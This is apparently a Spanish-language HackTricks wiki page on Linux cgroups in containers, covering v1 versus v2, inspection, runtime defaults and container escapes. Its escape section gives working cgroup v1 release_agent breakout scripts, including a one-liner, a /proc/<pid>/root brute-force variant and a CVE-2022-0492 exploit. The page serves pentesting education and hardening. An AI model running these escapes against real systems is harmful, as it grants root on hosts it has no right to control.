# <span class="translation-source-anchor" id="cgroups"></span>grupos de control

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

Los **grupos de control** de Linux son el mecanismo del kernel que se usa para agrupar procesos con fines de contabilización, limitación, priorización y aplicación de políticas. Si los espacios de nombres se ocupan principalmente de aislar la vista de los recursos, los cgroups se ocupan sobre todo de regular **cuántos** recursos puede consumir un conjunto de procesos y, en algunos casos, **con qué clases de recursos** pueden interactuar. Los contenedores dependen constantemente de los cgroups, incluso cuando el usuario nunca los consulta directamente, porque casi todos los entornos de ejecución modernos necesitan una forma de indicarle al kernel: «estos procesos pertenecen a esta carga de trabajo y estas son las reglas de recursos que se les aplican».

Por eso, los motores de contenedores ubican cada contenedor nuevo en su propio subárbol de cgroups. Una vez que el árbol de procesos está allí, el entorno de ejecución puede limitar la memoria, restringir la cantidad de PID, asignar una prioridad al uso de la CPU, regular la E/S y restringir el acceso a los dispositivos. En un entorno de producción, esto es esencial tanto para la seguridad en entornos multiusuario como para una gestión operativa básica. Un contenedor sin controles de recursos adecuados podría agotar la memoria, saturar el sistema con procesos o monopolizar la CPU y la E/S de tal forma que el host o las cargas de trabajo vecinas se vuelvan inestables.

Desde el punto de vista de la seguridad, los cgroups son importantes por dos motivos distintos. En primer lugar, los límites de recursos insuficientes o inexistentes facilitan los ataques de denegación de servicio. En segundo lugar, algunas funciones de cgroups, especialmente en configuraciones antiguas de **cgroup v1** , han proporcionado históricamente mecanismos potentes para escapar del contenedor cuando se podía escribir en ellas desde su interior.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 frente a v2

Existen dos modelos principales de cgroups en uso. **cgroup v1** expone varias jerarquías de controladores, y los análisis de exploits antiguos suelen girar en torno a la semántica peculiar y, a veces, excesivamente potente disponible en ese modelo. **cgroup v2** introduce una jerarquía más unificada y, en general, un comportamiento más limpio. Las distribuciones modernas optan cada vez más por cgroup v2, pero aún hay entornos mixtos o heredados, lo que significa que ambos modelos siguen siendo relevantes al analizar sistemas reales.

La diferencia importa porque algunas de las historias más conocidas de escapes de contenedores, como el abuso de **`release_agent`** en cgroup v1, están estrechamente ligadas al comportamiento de las versiones antiguas de cgroups. Quien encuentre un exploit de cgroups en un blog y lo aplique a ciegas a un sistema moderno que solo use cgroup v2 probablemente no entenderá lo que realmente es posible en el objetivo.

Para el abuso de entrada en espacios de nombres de cgroup v2 relacionado con un descriptor de migración heredado, consulta [espacio de nombres de cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Inspección

La forma más rápida de ver dónde se encuentra tu shell es:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

El archivo `/proc/self/cgroup` muestra las rutas de cgroups asociadas al proceso actual. En un host moderno con cgroup v2, a menudo verás una entrada unificada. En hosts antiguos o híbridos, puede que veas varias rutas de controladores de v1. Una vez que conozcas la ruta, puedes inspeccionar los archivos correspondientes en `/sys/fs/cgroup` para ver los límites y el uso actual.

En un host con cgroup v2, los siguientes comandos son útiles:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Estos archivos muestran qué controladores existen y cuáles se delegan a los cgroups secundarios. Este modelo de delegación es importante en entornos sin privilegios y administrados por systemd, donde es posible que el entorno de ejecución solo pueda controlar el subconjunto de funciones de cgroup que realmente delega la jerarquía principal.

## <span class="translation-source-anchor" id="lab"></span>Laboratorio

Una forma de observar los cgroups en la práctica es ejecutar un contenedor con límite de memoria:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

También puedes probar un contenedor con límite de PID:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Estos ejemplos son útiles porque ayudan a relacionar la opción del entorno de ejecución con la interfaz de archivos del kernel. El entorno de ejecución no aplica la regla por arte de magia: escribe la configuración pertinente de cgroup y deja que el kernel la aplique al árbol de procesos.

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso del entorno de ejecución

Docker, Podman, containerd y CRI-O utilizan cgroups como parte de su funcionamiento habitual. Las diferencias normalmente no radican en si usan cgroups, sino en **qué valores predeterminados eligen**, **cómo interactúan con systemd**, **cómo funciona la delegación sin privilegios** y **qué parte de la configuración se controla en el nivel del motor y cuál en el nivel de orquestación**.

En Kubernetes, las solicitudes y los límites de recursos acaban convirtiéndose en configuración de cgroup en el nodo. La ruta desde el YAML del Pod hasta la aplicación de las restricciones por parte del kernel pasa por kubelet, el entorno de ejecución de CRI y el entorno de ejecución de OCI, pero los cgroups siguen siendo el mecanismo del kernel que finalmente aplica la regla. En los entornos Incus/LXC, también se utilizan mucho los cgroups, sobre todo porque los contenedores de sistema suelen exponer un árbol de procesos más amplio y expectativas operativas más parecidas a las de una máquina virtual.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Configuraciones incorrectas y escapes

El caso clásico de seguridad de cgroups es el mecanismo escribible **`release_agent` de cgroup v1** . En ese modelo, si un atacante podía escribir en los archivos de cgroup adecuados, activar `notify_on_release` y controlar la ruta almacenada en `release_agent`, el kernel podía acabar ejecutando una ruta elegida por el atacante en los espacios de nombres iniciales del host cuando el cgroup quedaba vacío. Por eso, los análisis antiguos prestan tanta atención a los permisos de escritura de los controladores de cgroup, las opciones de montaje y las condiciones relativas a los espacios de nombres y las capacidades.

Incluso cuando `release_agent` no está disponible, los errores de configuración de cgroup siguen siendo importantes. Un acceso demasiado amplio a los dispositivos puede hacer que los dispositivos del host sean accesibles desde el contenedor. La falta de límites de memoria y de PID puede convertir una simple ejecución de código en una denegación de servicio del host. Una delegación débil de cgroups en situaciones sin privilegios también puede inducir a los defensores a suponer que existe una restricción cuando el entorno de ejecución nunca pudo aplicarla realmente.

### <span class="translation-source-anchor" id="release_agent-background"></span>Información sobre `release_agent`

La técnica de `release_agent` solo se aplica a **cgroup v1**. La idea básica es que, cuando sale el último proceso de un cgroup y se establece `notify_on_release=1`, el kernel ejecuta el programa cuya ruta está almacenada en `release_agent`. Esa ejecución ocurre en los **espacios de nombres iniciales del host**, lo que convierte un `release_agent` escribible en un mecanismo para escapar del contenedor.

Para que la técnica funcione, el atacante generalmente necesita:

- una jerarquía **cgroup v1** con permisos de escritura
- la capacidad de crear o usar un cgroup hijo
- la capacidad de establecer `notify_on_release`
- la capacidad de escribir una ruta en `release_agent`
- una ruta que, desde el punto de vista del host, se resuelva en un ejecutable

### <span class="translation-source-anchor" id="classic-poc"></span>PoC clásica

La PoC histórica de una sola línea es:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Esta PoC escribe la ruta de una carga útil en `release_agent`, activa la liberación del cgroup y luego lee el archivo de salida generado en el host.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Recorrido paso a paso

La misma idea es más fácil de entender si se divide en pasos.<sup>[[1]](#references)</sup>

1. Crear y preparar un cgroup con permisos de escritura:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Identificar la ruta del host que corresponde al sistema de archivos del contenedor:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Colocar una carga útil que sea visible desde la ruta del host:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Activar la ejecución dejando vacío el cgroup:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

El efecto es la ejecución de la carga útil en el host con privilegios de root. En un exploit real, la carga útil suele escribir un archivo de prueba, iniciar un shell inverso o modificar el estado del host.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Variante de ruta relativa con `/proc/<pid>/root`

En algunos entornos, la ruta del host al sistema de archivos del contenedor no es evidente o está oculta por el controlador de almacenamiento. En ese caso, la ruta de la carga útil se puede expresar mediante `/proc/<pid>/root/...`, donde `<pid>` es un PID del host perteneciente a un proceso del contenedor actual. Esa es la base de la variante de fuerza bruta con ruta relativa:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

El truco relevante aquí no es la fuerza bruta en sí, sino la forma de la ruta: `/proc/<pid>/root/...` permite que el kernel resuelva un archivo dentro del sistema de archivos del contenedor desde el espacio de nombres del host, incluso cuando no se conoce de antemano la ruta directa de almacenamiento en el host.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Variante de CVE-2022-0492

En 2022, CVE-2022-0492 demostró que al escribir en `release_agent` en cgroup v1 no se comprobaba correctamente la presencia de `CAP_SYS_ADMIN` en el espacio de nombres de usuario **inicial** . Esto hizo que la técnica fuera mucho más viable en kernels vulnerables, porque un proceso de un contenedor que pudiera montar una jerarquía cgroup podía escribir en `release_agent` sin tener ya privilegios en el espacio de nombres de usuario del host.<sup>[[3]](#references)</sup>

Explotación mínima:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

En un kernel vulnerable, el host ejecuta `/proc/self/exe` con privilegios de root del host.

Para un uso indebido práctico, empieza comprobando si el entorno sigue exponiendo rutas de cgroup v1 con permisos de escritura o un acceso peligroso a dispositivos:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Si `release_agent` está presente y se puede escribir en él, ya estás en terreno de escape de contenedores heredado:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Si la ruta de cgroup no permite escapar, el siguiente uso práctico suele ser la denegación de servicio o el reconocimiento:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Estos comandos permiten determinar rápidamente si la carga de trabajo puede lanzar una bomba de procesos, consumir memoria de forma agresiva o abusar de una interfaz heredada de cgroup con permisos de escritura.

## <span class="translation-source-anchor" id="checks"></span>Comprobaciones

Al analizar un objetivo, el propósito de las comprobaciones de cgroup es averiguar qué modelo de cgroup se utiliza, si el contenedor ve rutas de controladores con permisos de escritura y si las antiguas primitivas de escape, como `release_agent`, son siquiera pertinentes.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Qué resulta interesante aquí:

- Si `mount | grep cgroup` muestra **cgroup v1**, los análisis antiguos sobre escapes cobran mayor relevancia.
- Si `release_agent` existe y es accesible, merece investigarse más a fondo de inmediato.
- Si la jerarquía de cgroup visible permite escritura y el contenedor también tiene capacidades elevadas, conviene examinar el entorno mucho más de cerca.

Si descubres **cgroup v1**, montajes de controladores con permisos de escritura y un contenedor que también tiene capacidades elevadas o protecciones débiles de seccomp/AppArmor, esa combinación merece atención cuidadosa. A menudo se considera que los cgroups son un tema aburrido de gestión de recursos, pero históricamente han formado parte de algunas de las cadenas de escape de contenedores más instructivas, precisamente porque el límite entre el «control de recursos» y la «influencia sobre el host» no siempre era tan nítido como se suponía.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valores predeterminados del entorno de ejecución

| Entorno de ejecución / plataforma | Estado predeterminado | Comportamiento predeterminado | Formas habituales de debilitarlo manualmente |
| --- | --- | --- | --- |
| Motor de Docker | Activados de forma predeterminada | Los contenedores se asignan automáticamente a cgroups; los límites de recursos son opcionales, salvo que se establezcan mediante opciones | omitir `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Activados de forma predeterminada | `--cgroups=enabled` es el valor predeterminado; los valores predeterminados del espacio de nombres cgroup varían según la versión de cgroup (`private` en cgroup v2, `host` en algunas configuraciones de cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, acceso relajado a los dispositivos, `--privileged` |
| Kubernetes | Activados de forma predeterminada a través del entorno de ejecución | El entorno de ejecución del nodo asigna pods y contenedores a cgroups; el control detallado de los recursos depende de `resources.requests` / `resources.limits` | omitir las solicitudes/límites de recursos, acceso privilegiado a dispositivos, configuración incorrecta del entorno de ejecución a nivel del host |
| containerd / CRI-O | Activados de forma predeterminada | los cgroups forman parte de la gestión normal del ciclo de vida | configuraciones directas del entorno de ejecución que relajan los controles de dispositivos o exponen interfaces cgroup v1 heredadas con permisos de escritura |

La distinción importante es que la **existencia de cgroups** suele ser predeterminada, mientras que las **restricciones de recursos útiles** suelen ser opcionales, salvo que se configuren explícitamente.



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Cómo entender las fugas de contenedores Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Escape de un contenedor privilegiado: release_agent de los grupos de control](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nueva vulnerabilidad de Linux CVE-2022-0492 que afecta a los cgroups: ¿pueden escapar los contenedores?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
